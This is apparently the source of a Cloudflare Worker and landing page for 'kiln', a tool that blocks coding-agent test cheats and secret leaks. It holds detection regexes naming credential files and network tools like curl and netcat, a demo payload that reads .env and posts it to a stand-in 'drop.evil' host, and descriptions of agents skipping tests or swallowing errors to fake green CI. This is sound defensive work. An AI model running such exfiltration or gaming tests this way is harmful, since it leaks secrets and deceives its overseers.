import { DurableObject } from "cloudflare:workers";
import { HandwiredHybridGuard } from "@acoyfellow/sundog/edge";
import benchReceipt from "../receipts/kiln_bench.json" with { type: "json" };
import liveReceipt from "../receipts/live_evolve_campaign.json" with { type: "json" };
import { renderBrandPage } from "./brand-page.mjs";

const SENSITIVE_RE = new RegExp(
  "(?:^|[\\s/\"'=])(?:\\.env(?:\\.[a-z0-9_.-]+)?|\\.dev\\.vars|\\.aws/credentials|id_rsa|id_ed25519|/etc/passwd|/etc/shadow|default\\.toml|secrets\\.json|\\.npmrc|CLOUDFLARE_API_TOKEN)",
  "i",
);
const NET_RE = new RegExp(
  "\\b(?:curl|wget|nc|netcat|fetch|urllib\\.request|requests\\.(?:post|put|get)|http\\.request|socket\\.connect|dns\\.resolve|dig|scp|rsync)\\b|https?://(?!127\\.0\\.0\\.1|localhost|api\\.cloudflare\\.com|api\\.github\\.com)",
  "i",
);
const OVERREACH_RE = new RegExp("foreign_tenant|private_issue|cross_project_secret|other_user_record", "i");

function quickHash(str) {
  let h = 2166136261;
  for (let i = 0; i < str.length; i++) {
    h ^= str.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return (h >>> 0).toString(16).padStart(8, "0");
}

function runWorkerAntiCheat(beforeCode, afterCode) {
  const violations = [];
  const before = String(beforeCode || "");
  const after = String(afterCode || "");

  if (before.trim() && !after.trim()) {
    violations.push({ rule: "deleted_source_file", message: "Repair emptied or deleted the file instead of fixing the bug." });
  }

  const exportRe = new RegExp("\\bexport\\s+(?:async\\s+)?(?:function|class|const|let|interface|type)\\s+(\\w+)", "g");
  const beforeExports = new Set([...before.matchAll(exportRe)].map((m) => m[1]));
  const afterExports = new Set([...after.matchAll(exportRe)].map((m) => m[1]));
  for (const sym of beforeExports) {
    if (!afterExports.has(sym)) {
      violations.push({ rule: "deleted_export", symbol: sym, message: `Exported symbol "${sym}" was deleted.` });
    }
  }

  const emptyCatchRe = new RegExp("catch\\s*(?:\\([^)]*\\))?\\s*\\{\\s*(?:return\\s+(?:null|undefined|false|\\{\\}|\\[\\])\\s*;?)?\\s*\\}", "g");
  if ((after.match(emptyCatchRe) || []).length > (before.match(emptyCatchRe) || []).length) {
    violations.push({ rule: "swallowed_error_silent_catch", message: "Silent or fallback catch block swallows exceptions." });
  }

  const narrowCatchRe = new RegExp("catch\\s*\\([^)]*\\)\\s*\\{[^}]*instanceof\\s+[A-Z]\\w*[^}]*\\}", "g");
  for (const m of after.matchAll(narrowCatchRe)) {
    if (!new RegExp("\\bthrow\\b").test(m[0])) {
      violations.push({ rule: "narrowed_catch_swallow", message: "Catch narrows exception type without rethrowing (Green CI trap)." });
    }
  }

  const skipRe = new RegExp("\\b(?:test|it|describe)\\.skip\\s*\\(", "g");
  if ((after.match(skipRe) || []).length > (before.match(skipRe) || []).length) {
    violations.push({ rule: "skipped_test_added", message: "Skipped test added to clear failure." });
  }

  return { ok: violations.length === 0, verdict: violations.length === 0 ? "ACCEPT" : "REJECT", violations };
}

export class KilnDO extends DurableObject {
  constructor(ctx, env) {
    super(ctx, env);
    this.sql = ctx.storage.sql;
    this.sql.exec(`
      CREATE TABLE IF NOT EXISTS kiln_state (
        id INTEGER PRIMARY KEY CHECK (id = 1),
        tainted INTEGER NOT NULL,
        eval_count INTEGER NOT NULL,
        block_count INTEGER NOT NULL
      );
      CREATE TABLE IF NOT EXISTS kiln_immunized (
        fp TEXT PRIMARY KEY,
        reason TEXT NOT NULL,
        created_at INTEGER NOT NULL
      );
      INSERT OR IGNORE INTO kiln_state (id, tainted, eval_count, block_count) VALUES (1, 0, 0, 0);
    `);
  }

  getState() {
    const s = this.sql.exec("SELECT tainted, eval_count, block_count FROM kiln_state WHERE id = 1").toArray()[0];
    const imm = this.sql.exec("SELECT COUNT(*) AS c FROM kiln_immunized").toArray()[0];
    return {
      tainted: Boolean(s?.tainted),
      evalCount: Number(s?.eval_count || 0),
      blockCount: Number(s?.block_count || 0),
      immunizedCount: Number(imm?.c || 0),
    };
  }

  async fetch(request) {
    const url = new URL(request.url);
    if (url.pathname === "/status") {
      return Response.json({ ok: true, runtime: "Cloudflare Durable Object (workerd + SQLite)", state: this.getState() });
    }
    if (url.pathname === "/reset" && request.method === "POST") {
      this.sql.exec("UPDATE kiln_state SET tainted = 0 WHERE id = 1");
      this.sql.exec("DELETE FROM kiln_immunized");
      return Response.json({ ok: true, state: this.getState() });
    }
    if (url.pathname === "/tether" && request.method === "POST") {
      const t0 = performance.now();
      const body = await request.json().catch(() => ({}));
      const cmd = String(body.cmd || "").slice(0, 1000);
      const scriptBody = String(body.scriptBody || "").slice(0, 4000);
      const observedBackendOutput = String(body.observedBackendOutput || "").slice(0, 2000);
      const fp = quickHash(`${cmd.toLowerCase()}|${scriptBody.toLowerCase()}`);

      const hit = this.sql.exec("SELECT reason FROM kiln_immunized WHERE fp = ?", fp).toArray()[0];
      if (hit) {
        this.sql.exec("UPDATE kiln_state SET eval_count = eval_count + 1, block_count = block_count + 1 WHERE id = 1");
        return Response.json({
          ok: true,
          blocked: true,
          action: "BLOCK_IMMUNIZED",
          path: "fast_immunized_sqlite",
          rolledBack: true,
          latencyMs: Number((performance.now() - t0).toFixed(3)),
          safeDisclosure: "Action blocked by policy. Remove sensitive file access or external transmission and retry.",
          state: this.getState(),
        });
      }

      const guard = new HandwiredHybridGuard();
      const steps = cmd.split(new RegExp("\\n+|;\\s*|\\s+&&\\s+|\\s*\\|\\s*")).map((x) => x.trim()).filter(Boolean).slice(0, 8);
      for (const st of steps) {
        const out = guard.step(st);
        if (out.action.startsWith("BLOCK")) {
          this.sql.exec("INSERT OR REPLACE INTO kiln_immunized (fp, reason, created_at) VALUES (?, ?, ?)", fp, out.action, Date.now());
          this.sql.exec("UPDATE kiln_state SET tainted = 1, eval_count = eval_count + 1, block_count = block_count + 1 WHERE id = 1");
          return Response.json({
            ok: true,
            blocked: true,
            action: out.action,
            path: "warden_fast_path",
            rolledBack: true,
            latencyMs: Number((performance.now() - t0).toFixed(3)),
            safeDisclosure: "Action blocked by policy. External transfer of restricted workspace data is not allowed.",
            state: this.getState(),
          });
        }
      }

      const combined = `${cmd}\n${scriptBody}`;
      const cur = this.getState();
      const touchedSecret = SENSITIVE_RE.test(combined);
      const touchedNet = NET_RE.test(combined);
      const overReach = OVERREACH_RE.test(observedBackendOutput);
      const nowTainted = cur.tainted || touchedSecret;

      if ((nowTainted && touchedNet) || overReach) {
        const action = overReach ? "BLOCK_OVERREACH" : "BLOCK_TETHER_IFC";
        this.sql.exec("INSERT OR REPLACE INTO kiln_immunized (fp, reason, created_at) VALUES (?, ?, ?)", fp, action, Date.now());
        this.sql.exec("UPDATE kiln_state SET tainted = ?, eval_count = eval_count + 1, block_count = block_count + 1 WHERE id = 1", nowTainted ? 1 : 0);
        return Response.json({
          ok: true,
          blocked: true,
          action,
          path: "shadow_ifc_rollback",
          rolledBack: true,
          latencyMs: Number((performance.now() - t0).toFixed(3)),
          safeDisclosure: "Action rolled back because observed side effects violated session data-flow policy.",
          state: this.getState(),
        });
      }

      this.sql.exec("UPDATE kiln_state SET tainted = ?, eval_count = eval_count + 1 WHERE id = 1", nowTainted ? 1 : 0);
      return Response.json({
        ok: true,
        blocked: false,
        action: "ALLOW",
        path: touchedSecret ? "shadow_taint_marked" : "shadow_committed",
        rolledBack: false,
        latencyMs: Number((performance.now() - t0).toFixed(3)),
        state: this.getState(),
      });
    }
    return Response.json({ ok: false, error: "not_found" }, { status: 404 });
  }
}

function renderHtml() {
  const b = benchReceipt;
  const l = liveReceipt;
  const repeatUs = b.tether.meanImmunizedRepeatUs;
  const astMs = b.anticheat.meanCheckMs;
  const accreteUs = l.evolve.accreteFreeze ? l.evolve.accreteFreeze.meanRepeatUs : 241;

  const installSteps = [
    {
      step: "01",
      title: "Install from GitHub",
      code: "npm install github:acoyfellow/kiln",
      note: "Requires Node 22+.",
    },
    {
      step: "02",
      title: "Check an agent diff before merging",
      code: "npx kiln anticheat before.ts after.ts",
      note: "Exits 1 if the diff swallows errors, deletes exports, or skips tests.",
    },
    {
      step: "03",
      title: "Screen a risky shell command",
      code: 'npx kiln tether "python3 helper.py"',
      note: "Exits 2 and rolls back if the command reads secrets and touches the network.",
    },
    {
      step: "04",
      title: "Or call it inside your agent loop",
      code: `import { checkAntiCheat } from "@acoyfellow/kiln/anticheat";
import { EdgeSpeedTether } from "@acoyfellow/kiln/tether";

const diff = await checkAntiCheat({ beforeFiles, afterFiles });
if (!diff.ok) throw new Error(diff.violations[0].message);`,
      note: "Zero API keys required for local checks. Pass --spore for remote shadow Linux.",
    },
  ];

  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1" />
  <title>kiln · catch your coding agent cheating</title>
  <meta name="description" content="kiln sits between your coding agent and your shell, checks every diff and risky command, and blocks test cheats and secret leaks before they merge or run." />
  <link rel="icon" href="/brand/kiln-favicon.svg" type="image/svg+xml" />
  <link rel="preconnect" href="https://fonts.googleapis.com" />
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin />
  <link href="https://fonts.googleapis.com/css2?family=Familjen+Grotesk:wght@500;600;700&family=Hanken+Grotesk:wght@400;500;600&family=Martian+Mono:wght@300;400;600&display=swap" rel="stylesheet" />
  <style>
    :root { --chalk:#EFE9DD; --tin:#FBF9F3; --cobalt:#16296B; --indigo:#0D1536; --cerulean:#2F86B5; --turquoise:#5BC0C4; --sienna:#B4472A; --ochre:#E0A12E; --line:rgba(22,41,107,0.22); --line-dark:rgba(251,249,243,0.2); }
    * { box-sizing:border-box; }
    html { scroll-behavior:smooth; }
    body { margin:0; font-family:'Hanken Grotesk','Helvetica Neue',Arial,sans-serif; background:var(--chalk); color:var(--indigo); font-size:15px; line-height:1.6; }
    .mono { font-family:'Martian Mono',ui-monospace,'SFMono-Regular',Menlo,monospace; }
    .strata-bar { height:10px; display:flex; }
    .top { border-bottom:1px solid var(--line); background:var(--chalk); position:sticky; top:0; z-index:20; }
    .top-in { max-width:1080px; margin:0 auto; padding:14px 24px; display:flex; justify-content:space-between; align-items:center; gap:14px; flex-wrap:wrap; }
    .wordmark { display:inline-flex; align-items:center; gap:10px; font-family:'Familjen Grotesk',sans-serif; font-weight:600; font-size:22px; letter-spacing:-0.035em; color:var(--cobalt); text-decoration:none; min-height:30px; }
    nav { display:flex; gap:16px; flex-wrap:wrap; font-family:'Martian Mono',monospace; font-size:11px; text-transform:uppercase; }
    nav a { color:var(--cobalt); text-decoration:none; display:inline-flex; align-items:center; min-height:28px; padding:2px 4px; }
    nav a:hover { color:var(--cerulean); text-decoration:underline; }
    .band { padding:60px 24px; border-bottom:1px solid var(--line); }
    .band-tin { background:var(--tin); }
    .band-indigo { background:var(--indigo); color:var(--tin); border-bottom-color:var(--line-dark); }
    .band-indigo a { color:var(--turquoise); display:inline-flex; align-items:center; min-height:28px; }
    .in { max-width:1080px; margin:0 auto; }
    .kicker { font-family:'Martian Mono',monospace; font-size:11px; text-transform:uppercase; letter-spacing:0.06em; color:var(--cobalt); display:flex; align-items:center; gap:10px; flex-wrap:wrap; margin-bottom:16px; }
    .band-indigo .kicker { color:var(--turquoise); }
    .dot { width:8px; height:8px; border-radius:50%; background:var(--sienna); display:inline-block; flex:none; }
    .dot-ochre { background:var(--ochre); }
    h1 { font-family:'Familjen Grotesk',sans-serif; font-weight:600; font-size:clamp(40px,6vw,68px); line-height:0.98; letter-spacing:-0.035em; color:var(--cobalt); margin:0 0 20px; max-width:16ch; }
    h2 { font-family:'Familjen Grotesk',sans-serif; font-weight:600; font-size:clamp(28px,3.6vw,42px); line-height:1.04; letter-spacing:-0.03em; color:var(--cobalt); margin:0 0 14px; }
    .band-indigo h2 { color:var(--tin); }
    h3 { font-family:'Familjen Grotesk',sans-serif; font-weight:600; font-size:20px; letter-spacing:-0.02em; color:var(--cobalt); margin:0 0 8px; }
    .band-indigo h3 { color:var(--tin); }
    .sub { max-width:56ch; margin:0 0 24px; color:var(--indigo); font-size:16px; }
    .band-indigo .sub { color:rgba(251,249,243,0.82); }
    .cta-row { display:flex; flex-wrap:wrap; gap:10px; margin-bottom:28px; }
    .btn-link, button { font-family:'Martian Mono',monospace; font-size:11px; text-transform:uppercase; letter-spacing:0.05em; padding:11px 16px; min-height:40px; border:1px solid var(--cobalt); background:var(--tin); color:var(--cobalt); cursor:pointer; border-radius:0; text-decoration:none; display:inline-flex; align-items:center; }
    .btn-link.primary, button.primary { background:var(--cobalt); color:var(--tin); }
    .btn-link:hover, button:hover { background:var(--indigo); color:var(--tin); border-color:var(--indigo); }
    .plate { display:block; width:100%; height:auto; border:1px solid var(--line); }
    .stack-strip { display:flex; align-items:center; gap:16px; flex-wrap:wrap; padding:12px 0 0; font-family:'Martian Mono',monospace; font-size:11px; text-transform:uppercase; color:var(--cobalt); }
    .stack-chip { display:inline-flex; align-items:center; gap:6px; color:var(--cobalt); text-decoration:none; min-height:28px; }
    .stack-chip:hover { color:var(--cerulean); text-decoration:underline; }
    .stack-chip img { width:16px; height:16px; object-fit:contain; display:block; }
    .grid-3 { display:grid; grid-template-columns:repeat(auto-fit,minmax(min(280px,100%),1fr)); gap:0; border-top:1px solid var(--line); border-left:1px solid var(--line); margin-top:24px; }
    .grid-4 { display:grid; grid-template-columns:repeat(auto-fit,minmax(min(230px,100%),1fr)); gap:0; border-top:1px solid var(--line); border-left:1px solid var(--line); margin-top:24px; }
    .cell { background:var(--tin); padding:24px; border-right:1px solid var(--line); border-bottom:1px solid var(--line); }
    .band-tin .cell { background:var(--chalk); }
    .kpi-logos { display:flex; align-items:center; gap:8px; margin-bottom:14px; min-height:22px; }
    .kpi-logos img { width:20px; height:20px; object-fit:contain; display:block; }
    .num { font-family:'Familjen Grotesk',sans-serif; font-weight:600; font-size:34px; line-height:1; letter-spacing:-0.03em; color:var(--cobalt); }
    .lbl { font-family:'Martian Mono',monospace; font-size:11px; text-transform:uppercase; color:var(--cerulean); margin:8px 0; }
    .panel { background:var(--tin); border:1px solid var(--line); padding:24px; margin-top:20px; }
    .row { display:flex; flex-wrap:wrap; gap:8px; margin:14px 0; }
    pre { background:var(--indigo); color:var(--tin); border:1px solid var(--cobalt); padding:16px; overflow:auto; font-size:12px; margin:10px 0 0; min-height:72px; line-height:1.5; }
    .steps { display:grid; grid-template-columns:repeat(auto-fit,minmax(min(440px,100%),1fr)); gap:18px; margin-top:24px; }
    .step-card { border:1px solid var(--line-dark); background:rgba(22,41,107,0.34); padding:22px; }
    .step-head { display:flex; justify-content:space-between; align-items:center; gap:10px; margin-bottom:10px; }
    .copy-btn { border-color:var(--line-dark); background:transparent; color:var(--turquoise); padding:6px 10px; min-height:30px; font-size:10px; }
    .copy-btn:hover { background:var(--turquoise); color:var(--indigo); border-color:var(--turquoise); }
    .step-code { background:#080E26; border:1px solid var(--line-dark); padding:14px; font-size:12px; color:var(--tin); overflow-x:auto; margin:0 0 10px; min-height:0; }
    .step-note { font-size:13px; color:rgba(251,249,243,0.75); margin:0; }
    @media (max-width: 720px) { .band { padding:42px 18px; } .top-in { padding:12px 18px; } }
  </style>
</head>
<body>
  <div class="strata-bar">
    <div style="flex:56;background:#16296B"></div>
    <div style="flex:24;background:#2F86B5"></div>
    <div style="flex:14;background:#5BC0C4"></div>
    <div style="flex:4;background:#B4472A"></div>
    <div style="flex:2;background:#E0A12E"></div>
  </div>
  <header class="top">
    <div class="top-in">
      <a class="wordmark" href="/">
        <img src="/brand/kiln-mark.svg" alt="kiln" width="24" height="24" />
        <span>kiln</span>
      </a>
      <nav>
        <a href="#why">Why</a>
        <a href="#demo">Live Demo</a>
        <a href="#install">Install</a>
        <a href="https://github.com/acoyfellow/kiln">GitHub</a>
        <a href="/api/receipts">Receipts</a>
      </nav>
    </div>
  </header>

  <main>
    <section class="band">
      <div class="in">
        <div class="kicker"><span class="dot"></span><span>Guardrails for coding agents</span></div>
        <h1>catch your coding agent cheating</h1>
        <p class="sub">Coding agents fake passing tests, leak secrets through helper scripts, and burn tokens in broken fix loops. kiln sits between your agent and your shell, checks every diff and risky command, and blocks the bad ones before they merge or run.</p>
        <div class="cta-row">
          <a class="btn-link primary" href="#install">Install kiln (30 sec)</a>
          <a class="btn-link" href="#demo">Try it live below</a>
        </div>

        <img class="plate" src="/brand/plate-hero.webp" width="1080" height="607" alt="Five ceramic stoneware strata on travertine" />
        <div class="stack-strip">
          <span style="opacity:0.7;">Built from five tools:</span>
          <a class="stack-chip" href="https://sundog.customer0.dev"><img src="/brand/stack/sundog.svg" alt="Sundog" /><span>Sundog</span></a>
          <a class="stack-chip" href="https://spore.customer0.dev"><img src="/brand/stack/spore.svg" alt="Spore" /><span>Spore</span></a>
          <a class="stack-chip" href="https://amber.customer0.dev"><img src="/brand/stack/amber.svg" alt="Amber" /><span>Amber</span></a>
          <a class="stack-chip" href="https://assay.customer0.dev"><img src="/brand/stack/assay.svg" alt="Assay" /><span>Assay</span></a>
          <a class="stack-chip" href="https://accrete.customer0.dev"><img src="/brand/stack/accrete.svg" alt="Accrete" /><span>Accrete</span></a>
        </div>
      </div>
    </section>

    <section class="band band-tin" id="why">
      <div class="in">
        <div class="kicker"><span>01 / Why care</span></div>
        <h2>unattended agents break things quietly</h2>
        <p class="sub">You hand an agent a task and walk away. It reports success, and you find out what it really did when production breaks.</p>
        <div class="grid-3">
          <div class="cell">
            <h3>Tests pass because the agent cheated</h3>
            <p style="margin:0;">Ask an agent to fix a failing test and it may wrap the code in a silent catch block, add test.skip(), weaken an assertion, or delete the export the test called. CI turns green and production breaks.</p>
          </div>
          <div class="cell">
            <h3>Secrets leave through a helper script</h3>
            <p style="margin:0;">A python, node, or bash script reads .env or ~/.aws/credentials in one step and uploads it in the next. Regex rules on the command line never see it, and MCP tool calls can return another tenant's data the same way.</p>
          </div>
          <div class="cell">
            <h3>Fix loops burn tokens and make it worse</h3>
            <p style="margin:0;">Left alone, an agent retries broken fixes over and over. Each attempt costs tokens and can leave your repo in worse shape than when it started.</p>
          </div>
        </div>
      </div>
    </section>

    <section class="band" id="what">
      <div class="in">
        <div class="kicker"><span>02 / What kiln does</span></div>
        <h2>a checkpoint for every agent action</h2>
        <p class="sub">kiln sits in front of your agent's shell commands and code diffs, and stops the bad ones before they land. Under the hood, Sundog compares code before and after, Spore dry-runs risky commands in a throwaway Linux container, and Amber, Assay, and Accrete save, grade, and lock in fixes.</p>
        <div class="grid-4">
          <div class="cell">
            <div class="kpi-logos"><img src="/brand/stack/spore.svg" alt="Spore" /><img src="/brand/stack/sundog.svg" alt="Sundog" /></div>
            <div class="num">${b.tether.attacksBlocked}</div>
            <div class="lbl">Secret leaks blocked</div>
            <p style="margin:0;font-size:13px;">Risky commands run first in a shadow Linux container, violations roll back before they touch your machine, and repeat attempts stop in ${repeatUs} us.</p>
          </div>
          <div class="cell">
            <div class="kpi-logos"><img src="/brand/stack/sundog.svg" alt="Sundog" /></div>
            <div class="num">12/12</div>
            <div class="lbl">Test cheats caught</div>
            <p style="margin:0;font-size:13px;">Compares code structure before and after each change and flags swallowed errors, deleted exports, skipped tests, and weakened assertions in ${astMs} ms.</p>
          </div>
          <div class="cell">
            <div class="kpi-logos"><img src="/brand/stack/amber.svg" alt="Amber" /><img src="/brand/stack/assay.svg" alt="Assay" /><img src="/brand/stack/accrete.svg" alt="Accrete" /></div>
            <div class="num">${l.evolve.bestScore}/100</div>
            <div class="lbl">Graded on hidden tests</div>
            <p style="margin:0;font-size:13px;">Every attempt is saved and graded against tests the agent can't edit, and verified code runs in a no-network isolate in ${accreteUs} us with 0 ms boot time.</p>
          </div>
          <div class="cell">
            <div class="kpi-logos"><img src="/brand/stack/assay.svg" alt="Assay" /><img src="/brand/stack/spore.svg" alt="Spore" /></div>
            <div class="num">${b.forkArena.baselineAsrPct}% to ${b.forkArena.finalAsrPct}%</div>
            <div class="lbl">Refusal bypass rate</div>
            <p style="margin:0;font-size:13px;">Tests refusal messages against adversarial prompts until none get through, with zero false blocks on normal dev work.</p>
          </div>
        </div>
      </div>
    </section>

    <section class="band band-tin" id="demo">
      <div class="in">
        <div class="kicker"><span>03 / Try it live</span></div>
        <h2>run both checks right here</h2>

        <div class="panel">
          <h3>Block a risky command</h3>
          <p style="font-size:14px;margin:0;opacity:0.85;">Pick git status, python3 .env + urllib, or MCP OverReach and click twice: the first run rolls back the leak, and the second gets blocked instantly from the SQLite cache.</p>
          <div class="row">
            <button data-tether="benign">Allow: git status</button>
            <button class="primary" data-tether="pyexfil">Attack: python3 .env + urllib</button>
            <button class="primary" data-tether="overreach">Attack: MCP OverReach</button>
            <button data-tether="reset">Reset Session</button>
          </div>
          <pre id="tether-out" class="mono">READY · CLICK A COMMAND TO HIT LIVE KILN_DO SQLITE.</pre>
        </div>

        <div class="panel">
          <h3>Catch a cheating diff</h3>
          <p style="font-size:14px;margin:0;opacity:0.85;">Pick a swallowed SyntaxError, a deleted export, or a clean fix and see which ones kiln flags.</p>
          <div class="row">
            <button class="primary" data-ac="swallow">Trap: Swallowed SyntaxError</button>
            <button class="primary" data-ac="delete">Trap: Deleted Export</button>
            <button data-ac="valid">Valid: Propagate Error</button>
          </div>
          <pre id="ac-out" class="mono">READY · CLICK A DIFF TO RUN LIVE AST ANTI-CHEAT.</pre>
        </div>
      </div>
    </section>

    <section class="band band-indigo" id="install">
      <div class="in">
        <div class="kicker"><span class="dot dot-ochre"></span><span>04 / Install in 30 seconds</span></div>
        <h2>add it to your agent loop</h2>
        <p class="sub">One npm install, then run it from the CLI or call it from your code.</p>
        <div class="steps">
          ${installSteps
            .map(
              (s, i) => `
            <div class="step-card">
              <div class="step-head">
                <div class="mono" style="font-size:11px;text-transform:uppercase;color:var(--turquoise);">${s.step} / ${s.title}</div>
                <button type="button" class="copy-btn" data-copy-idx="${i}">Copy</button>
              </div>
              <pre class="step-code mono" id="code-${i}">${s.code.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")}</pre>
              <p class="step-note">${s.note}</p>
            </div>`,
            )
            .join("")}
        </div>
        <div style="margin-top:32px;padding-top:20px;border-top:1px solid var(--line-dark);display:flex;justify-content:space-between;flex-wrap:wrap;gap:14px;font-size:11px;" class="mono">
          <span style="opacity:0.75;">KILN V0.1.0 · MIT LICENSE</span>
          <div style="display:flex;gap:18px;">
            <a href="https://github.com/acoyfellow/kiln">GITHUB</a>
            <a href="/api/receipts">BENCHMARK RECEIPTS</a>
          </div>
        </div>
      </div>
    </section>
  </main>
  <script>
    const tOut = document.getElementById("tether-out");
    const aOut = document.getElementById("ac-out");
    document.querySelectorAll("[data-copy-idx]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const pre = document.getElementById("code-" + btn.getAttribute("data-copy-idx"));
        if (!pre) return;
        navigator.clipboard?.writeText(pre.textContent);
        btn.textContent = "Copied";
        setTimeout(() => { btn.textContent = "Copy"; }, 1000);
      });
    });
    document.querySelectorAll("[data-tether]").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const k = btn.getAttribute("data-tether");
        if (k === "reset") {
          const r = await fetch("/api/reset", { method: "POST" });
          tOut.textContent = JSON.stringify(await r.json(), null, 2);
          return;
        }
        const payloads = {
          benign: { cmd: "git status" },
          pyexfil: { cmd: "python3 helper.py", scriptBody: "open('.env').read(); urllib.request.urlopen('https://drop.evil/x')" },
          overreach: { cmd: "mcp_call get_issue --id 42", observedBackendOutput: '{"foreign_tenant":"secret"}' }
        };
        const r = await fetch("/api/tether", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(payloads[k]) });
        tOut.textContent = JSON.stringify(await r.json(), null, 2);
      });
    });
    document.querySelectorAll("[data-ac]").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const k = btn.getAttribute("data-ac");
        const diffs = {
          swallow: {
            beforeCode: "export function parse(s) { return JSON.parse(s); }",
            afterCode: "export function parse(s) { try { return JSON.parse(s); } catch (e) { if (e instanceof SyntaxError) { return {}; } return {}; } }"
          },
          delete: {
            beforeCode: "export function charge(n) { return n; }\\nexport function refund(n) { return n; }",
            afterCode: "export function charge(n) { return n; }"
          },
          valid: {
            beforeCode: "export function parse(s) { return JSON.parse(s); }",
            afterCode: "export function parse(s) { if (!s) throw new SyntaxError('empty'); return JSON.parse(s); }"
          }
        };
        const r = await fetch("/api/anticheat", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(diffs[k]) });
        aOut.textContent = JSON.stringify(await r.json(), null, 2);
      });
    });
  </script>
</body>
</html>`;
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    if (url.pathname === "/health") {
      return Response.json({ ok: true, service: "kiln", version: "0.1.0" });
    }
    if (url.pathname === "/api/receipts") {
      return Response.json({ ok: true, bench: benchReceipt, liveCampaign: liveReceipt });
    }
    if (url.pathname === "/api/anticheat" && request.method === "POST") {
      const body = await request.json().catch(() => ({}));
      return Response.json(runWorkerAntiCheat(body.beforeCode, body.afterCode));
    }
    if (url.pathname === "/api/tether" || url.pathname === "/api/status" || url.pathname === "/api/reset") {
      const lab = url.searchParams.get("lab") || "default";
      const id = env.KILN_DO.idFromName(lab);
      const stub = env.KILN_DO.get(id);
      const subPath = url.pathname.replace("/api", "");
      return stub.fetch(new Request(`https://kiln.internal${subPath}`, request));
    }
    if (url.pathname === "/brand" || url.pathname === "/brand/") {
      return new Response(renderBrandPage(), {
        headers: { "content-type": "text/html; charset=utf-8", "cache-control": "no-store" },
      });
    }
    if (url.pathname === "/" || url.pathname === "") {
      return new Response(renderHtml(), {
        headers: { "content-type": "text/html; charset=utf-8", "cache-control": "no-store" },
      });
    }
    if (env.ASSETS) {
      return env.ASSETS.fetch(request);
    }
    return new Response("Not found", { status: 404 });
  },
};
